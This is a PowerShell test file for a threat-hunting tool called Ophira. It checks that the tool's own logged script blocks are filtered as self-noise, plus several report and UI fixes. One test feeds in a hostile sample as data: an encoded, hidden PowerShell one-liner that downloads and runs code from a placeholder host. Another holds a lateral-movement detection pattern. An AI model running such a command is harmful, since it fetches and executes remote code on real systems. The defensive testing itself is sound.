# test_v427: hunt-side 4104 self-noise gate + UI fixes from the second UI review
#   1. Test-PsEventSelfNoise: a powershell_events 4104 row whose Message is OUR OWN
#      source (script-block logging captured Ophira's compile blocks during collection;
#      rule regexes then match their own literal text) is excluded everywhere 4104
#      Message is consumed. Marker-based, never process-name based.
#   2. Consumer gates: New-ReconSessions, New-PsDecode, R64, R65, R70, tamper builder
#      (R88-R91/R98), R72, R76 - all via $psSelfTest (Get-Command guarded, harness-safe).
#   3. Collector (module 4.2) excludes self-noise at source with an honest log line.
#   4. R92 skips all ProgramData (vendor telemetry DLLs, not just ProgramData\Microsoft).
#   5. Lead-card Why text clips at 300 chars (full text lives in the anchored section).
#   6. CSS: th,td overflow-wrap break-word (anywhere let columns squeeze mid-word).

$script:src = Get-Content (Join-Path $PSScriptRoot '..\Ophira.ps1') -Raw
$fail = 0
function Check { param([string]$Name, [bool]$Ok) if ($Ok) { Write-Host "[PASS] $Name" -ForegroundColor Green } else { $script:fail++; Write-Host "[FAIL] $Name" -ForegroundColor Red } }

# ---------- helper behavior ----------
function Get-Fn { param([string]$Name)
    $m = [regex]::Match($script:src, "(?s)function $Name \{.*?\r?\n\}")
    if (-not $m.Success) { throw "function $Name not found" }
    return $m.Value
}
Invoke-Expression (Get-Fn 'Test-PsEventSelfNoise')

Check 'H1 helper exists and is registered in SharedFunctions' ($src.Contains("'Test-PsEventSelfNoise'"))
Check 'H2 Ophira-source marker message is self-noise' (Test-PsEventSelfNoise ([pscustomobject]@{ Id = '4104'; Message = 'Creating Scriptblock text (10 of 11): ...$r89N++ & $find ... Get-CompromiseVerdict ...' }))
Check 'H3 attacker -enc payload is NOT self-noise' (-not (Test-PsEventSelfNoise ([pscustomobject]@{ Id = '4104'; Message = 'powershell -enc SQBFAFUA -nop -w hidden -c IEX(New-Object Net.WebClient).DownloadString(''http://x/y'')' })))
Check 'H4 benign admin scriptblock is NOT self-noise' (-not (Test-PsEventSelfNoise ([pscustomobject]@{ Id = '4104'; Message = 'Get-ChildItem C:\Logs -Recurse | Export-Csv C:\Temp\out.csv' })))
Check 'H5 empty/missing message is NOT self-noise' (-not (Test-PsEventSelfNoise ([pscustomobject]@{ Id = '4104'; Message = '' })) -and -not (Test-PsEventSelfNoise $null))
Check 'H6 rule-pattern-table compile chunk is self-noise (Attck=/Pat= shapes)' (Test-PsEventSelfNoise ([pscustomobject]@{ Id = '4104'; Message = 'Creating Scriptblock text (8 of 11): [pscustomobject]@{ Pat = ''(?i)MMC20\.Application''; Sev = ''medium''; Attck = ''T1021.003'' }' }))

# ---------- consumer gates (source pins) ----------
Check 'G1 New-ReconSessions 4104 arm gated' ($src.Contains('if ($psSelfTest -and (& $psSelfTest')) 
$gateSites = ([regex]::Matches($src, [regex]::Escape('$psSelfTest -and (& $psSelfTest'))).Count
Check 'G2 at least 8 gated consumer sites (recon, decode, R64, R65, R70, tamper, R72, R76)' ($gateSites -ge 8)
Check 'G3 guard var defined in New-HuntFindings' (($src.IndexOf('function New-HuntFindings') -lt $src.IndexOf('$psSelfTest = $null', $src.IndexOf('function New-HuntFindings'))) -and ($src.IndexOf('$psSelfTest = $null', $src.IndexOf('function New-HuntFindings')) -gt 0))
Check 'G4 guard var defined in New-PsDecode' ($src.Contains('function New-PsDecode') -and $src.IndexOf('$psSelfTest = $null', $src.IndexOf('function New-PsDecode')) -gt 0)
Check 'G5 guard var defined in New-ReconSessions' ($src.IndexOf('$psSelfTest = $null', $src.IndexOf('function New-ReconSessions')) -gt 0)
Check 'G6 guard is Get-Command based (harness-safe)' ($src.Contains('Get-Command Test-PsEventSelfNoise -ErrorAction SilentlyContinue'))

# ---------- collector ----------
Check 'C1 module 4.2 excludes self-noise 4104 at source' ($src.Contains('self-noise scriptblock(s) excluded'))

# ---------- R92 ProgramData ----------
Check 'M1 R92 skips all ProgramData (vendor telemetry DLLs too)' (-not $src.Contains('\\ProgramData\\Microsoft\\|\\WindowsApps') -and $src.Contains('\\ProgramData\\|\\WindowsApps'))

# ---------- lead Why clip ----------
Check 'L1 lead-card Why clips at 300 chars with a pointer to the full section' ($src.Contains("[truncated - full text in the"))

# ---------- CSS ----------
Check 'U1 main report th,td uses break-word (anywhere let columns squeeze mid-word)' ($src.Contains('th,td{border:1px solid var(--line);padding:7px 11px;text-align:left;overflow-wrap:break-word'))
Check 'U2 fleet/focus tables never reintroduce anywhere-wrap (mid-word squeeze)' (-not $src.Contains('th,td{border:1px solid #232b3d;padding:6px 10px;text-align:left;overflow-wrap:anywhere'))

Write-Host ''
if ($fail -eq 0) { Write-Host 'ALL PASS' -ForegroundColor Green } else { Write-Host "$fail FAILED" -ForegroundColor Red; exit 1 }
